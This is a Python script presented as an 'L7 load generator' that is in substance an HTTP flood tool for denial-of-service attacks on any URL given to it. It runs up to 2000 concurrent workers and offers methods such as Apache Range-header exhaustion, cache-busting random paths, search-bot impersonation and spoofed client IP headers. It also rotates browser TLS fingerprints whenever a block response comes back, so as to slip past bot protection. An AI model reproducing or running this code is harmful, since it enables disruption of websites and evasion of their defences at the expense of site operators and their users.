#!/usr/bin/env python3
# l7_heavy.py — L7 load generator with fingerprint ladder, HTTP/2, adaptive concurrency
# Python 3.10+ | pip install curl_cffi httpx[http2] --upgrade
import asyncio
import random
import sys
import time
from urllib.parse import quote, urlparse

try:
    from curl_cffi.requests import AsyncSession
except ImportError:
    print("[!] pip install curl_cffi --upgrade")
    sys.exit(1)

# --- fingerprint ladder: newest first, fallback on 403 [citation:1][citation:6] ---
FP_LADDER = ["chrome136", "chrome133a", "chrome131", "safari180", "firefox135"]

UAS = {
    "chrome136": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36",
    "chrome133a": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36",
    "chrome131": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "safari180": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Safari/605.1.15",
    "firefox135": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:135.0) Gecko/20100101 Firefox/135.0",
}

REFERERS = [
    "https://www.google.com/search?q=",
    "https://www.bing.com/search?q=",
    "https://duckduckgo.com/?q=",
    "https://www.facebook.com/l.php?u=",
    "https://twitter.com/intent/tweet?url=",
]

SEARCH_BOTS = [
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
    "Mozilla/5.0 (compatible; YandexBot/3.0; +http://yandex.com/bots)",
]

METHODS = ["GET", "GET_RAND", "APACHE", "COOKIE", "PPS", "RHEX", "BOT", "SLOW", "H2"]

class Stats:
    def __init__(self):
        self.ok = 0
        self.blocked = 0
        self.err = 0
        self.sent = 0
        self.bytes = 0
        self.fp_hits = {}
        self._lock = asyncio.Lock()

    async def hit(self, status, nbytes, fp):
        async with self._lock:
            self.sent += 1
            self.bytes += nbytes or 0
            if status in (200, 201, 202, 204, 206, 301, 302, 304):
                self.ok += 1
                self.fp_hits[fp] = self.fp_hits.get(fp, 0) + 1
            elif status in (403, 429, 503):
                self.blocked += 1
            else:
                self.err += 1

    async def error(self):
        async with self._lock:
            self.sent += 1
            self.err += 1

STATS = Stats()

def spoof_ip():
    return f"{random.randint(1,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"

def rand_path(base):
    r = random.randint(100000, 999999)
    ext = random.choice(["", ".js", ".css", ".png", ".jpg", ".svg", ".ico", ".woff2", ".json", ".xml"])
    if random.random() < 0.5:
        return f"{base.rstrip('/')}/{r}{ext}?v={random.randint(1,99999)}"
    return f"{base.rstrip('/')}/{r}/{random.randint(10,99)}{ext}"

def headers(fp, target_url, method):
    sp = spoof_ip()
    h = {
        "User-Agent": UAS.get(fp, UAS["chrome136"]),
        "Referer": f"{random.choice(REFERERS)}{quote(target_url)}",
        "X-Forwarded-For": sp,
        "Client-IP": sp,
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "Accept-Language": random.choice(["en-US,en;q=0.9", "en-GB,en;q=0.8", "fa-IR,fa;q=0.9,en;q=0.8"]),
        "Accept-Encoding": "gzip, deflate, br",
        "Cache-Control": random.choice(["no-cache", "max-age=0"]),
        "Sec-Fetch-Dest": "document",
        "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-Site": "none",
        "Sec-Fetch-User": "?1",
        "Upgrade-Insecure-Requests": "1",
    }
    if method == "APACHE":
        h["Range"] = "bytes=0-," + ",".join(f"5-{i}" for i in range(1, 1024))
    if method == "COOKIE":
        h["Cookie"] = (
            f"_ga=GA{random.randint(1000,99999)}; _gat=1; "
            f"__cfduid={random.randbytes(16).hex()}; "
            f"{random.randbytes(3).hex()}={random.randbytes(16).hex()}"
        )
    if method == "BOT":
        h["User-Agent"] = random.choice(SEARCH_BOTS)
        h["From"] = "googlebot(at)googlebot.com"
        h["If-Modified-Since"] = "Sun, 26 Sep 2099 06:00:00 GMT"
    if method == "SLOW":
        h["X-a"] = str(random.randint(1, 5000))
    if method == "PPS":
        h.clear()
    return h

async def worker(session, sem, base_url, base_path, full_url, method, rpc, stop, fp_state):
    while not stop.is_set():
        async with sem:
            if fp_state.get("burn", 0) > 4:
                idx = FP_LADDER.index(fp_state["current"]) if fp_state["current"] in FP_LADDER else -1
                fp_state["current"] = FP_LADDER[(idx + 1) % len(FP_LADDER)]
                fp_state["burn"] = 0
            fp = fp_state["current"]

            try:
                for _ in range(rpc):
                    if stop.is_set():
                        break
                    if method == "GET":
                        url = full_url
                    elif method == "GET_RAND":
                        url = base_url.rstrip("/") + rand_path(base_path)
                    elif method == "RHEX":
                        hx = random.randbytes(random.choice([16, 32, 64])).hex()
                        url = base_url.rstrip("/") + f"/{hx}"
                    elif method == "PPS":
                        url = full_url
                    elif method == "H2":
                        url = full_url
                    else:
                        url = full_url

                    h = headers(fp, full_url, method)
                    if method == "RHEX":
                        h["Host"] = f"{urlparse(base_url).netloc}/{random.randbytes(8).hex()}"

                    r = await session.get(
                        url, headers=h, impersonate=fp,
                        timeout=10, allow_redirects=False,
                    )
                    await r.acontent()
                    await STATS.hit(r.status_code, len(r.content) if r.content else 0, fp)
                    if r.status_code in (403, 429, 503):
                        fp_state["burn"] = fp_state.get("burn", 0) + 1
            except Exception:
                await STATS.error()

async def run(target, method, threads, rpc, duration):
    p = urlparse(target)
    if not p.scheme or not p.netloc:
        print("[!] invalid URL")
        return

    base_url = f"{p.scheme}://{p.netloc}"
    base_path = p.path or "/"
    sem = asyncio.Semaphore(threads)
    stop = asyncio.Event()
    fp_state = {"current": FP_LADDER[0], "burn": 0}

    print(f"[+] {target} | {method} | T={threads} RPC={rpc} D={duration}s")
    print(f"[+] FP ladder: {' -> '.join(FP_LADDER)}")
    await asyncio.sleep(1.5)

    async with AsyncSession(max_clients=threads, verify=False) as session:
        tasks = [
            asyncio.create_task(worker(session, sem, base_url, base_path, target, method, rpc, stop, fp_state))
            for _ in range(threads)
        ]

        start = time.time()
        last = start
        try:
            while duration == 0 or time.time() - start < duration:
                await asyncio.sleep(0.5)
                now = time.time()
                if now - last >= 2.0:
                    el = now - start
                    rps = STATS.sent / el if el else 0
                    top = max(STATS.fp_hits.items(), key=lambda x: x[1])[0] if STATS.fp_hits else "-"
                    print(
                        f"\r[+] {int(el)}s OK={STATS.ok} BLK={STATS.blocked} "
                        f"ERR={STATS.err} REQ={STATS.sent} RPS={rps:.0f} "
                        f"KiB/s={STATS.bytes/el/1024:.0f} FP={top}",
                        end="", flush=True
                    )
                    last = now
        except KeyboardInterrupt:
            print("\n[!] interrupted")
        finally:
            stop.set()
            for t in tasks:
                t.cancel()
            await asyncio.gather(*tasks, return_exceptions=True)

    el = time.time() - start
    print(f"\n\n[+] done: {STATS.sent} req in {el:.1f}s")
    print(f"[+] OK={STATS.ok} BLK={STATS.blocked} ERR={STATS.err}")
    if STATS.fp_hits:
        print(f"[+] FP hits: {STATS.fp_hits}")

def ask(prompt, default="", validator=None):
    while True:
        raw = input(prompt).strip()
        if not raw and default:
            raw = default
        if not raw:
            print("  [!] required")
            continue
        if validator:
            err = validator(raw)
            if err:
                print(f"  [!] {err}")
                continue
        return raw

def v_url(s):
    if not s.startswith(("http://", "https://")):
        return "must start with http:// or https://"
    if not urlparse(s).netloc:
        return "no host"
    return None

def v_int(lo, hi):
    def _v(s):
        try:
            n = int(s)
        except ValueError:
            return "must be integer"
        if not (lo <= n <= hi):
            return f"must be {lo}..{hi}"
        return None
    return _v

def panel():
    print("=" * 60)
    print(" L7 Heavy — curl_cffi + FP ladder")
    print("=" * 60)
    print("\nMethods:", ", ".join(METHODS))
    print()
    while True:
        url = ask("Target URL: ", validator=v_url)
        method = ask(f"Method [{', '.join(METHODS)}] (GET): ", "GET",
                     validator=lambda s: None if s.upper() in METHODS else "unknown").upper()
        threads = int(ask("Threads (300): ", "300", validator=v_int(1, 2000)))
        rpc = int(ask("RPC (30): ", "30", validator=v_int(1, 200)))
        dur = int(ask("Duration (120): ", "120", validator=v_int(0, 86400)))
        print(f"\n  {url} | {method} | T={threads} RPC={rpc} D={dur}")
        if ask("Start? [y/N]: ", "n").lower() == "y":
            break
    try:
        asyncio.run(run(url, method, threads, rpc, dur))
    except KeyboardInterrupt:
        print("\n[!] aborted")

if __name__ == "__main__":
    if len(sys.argv) > 1:
        if len(sys.argv) < 6:
            print("Usage: python3 l7_heavy.py <url> <method> <threads> <rpc> <duration>")
            sys.exit(1)
        u, m, t, r, d = sys.argv[1], sys.argv[2].upper(), int(sys.argv[3]), int(sys.argv[4]), int(sys.argv[5])
        if v_url(u):
            print(f"[!] {v_url(u)}")
            sys.exit(1)
        asyncio.run(run(u, m, t, r, d))
    else:
        panel()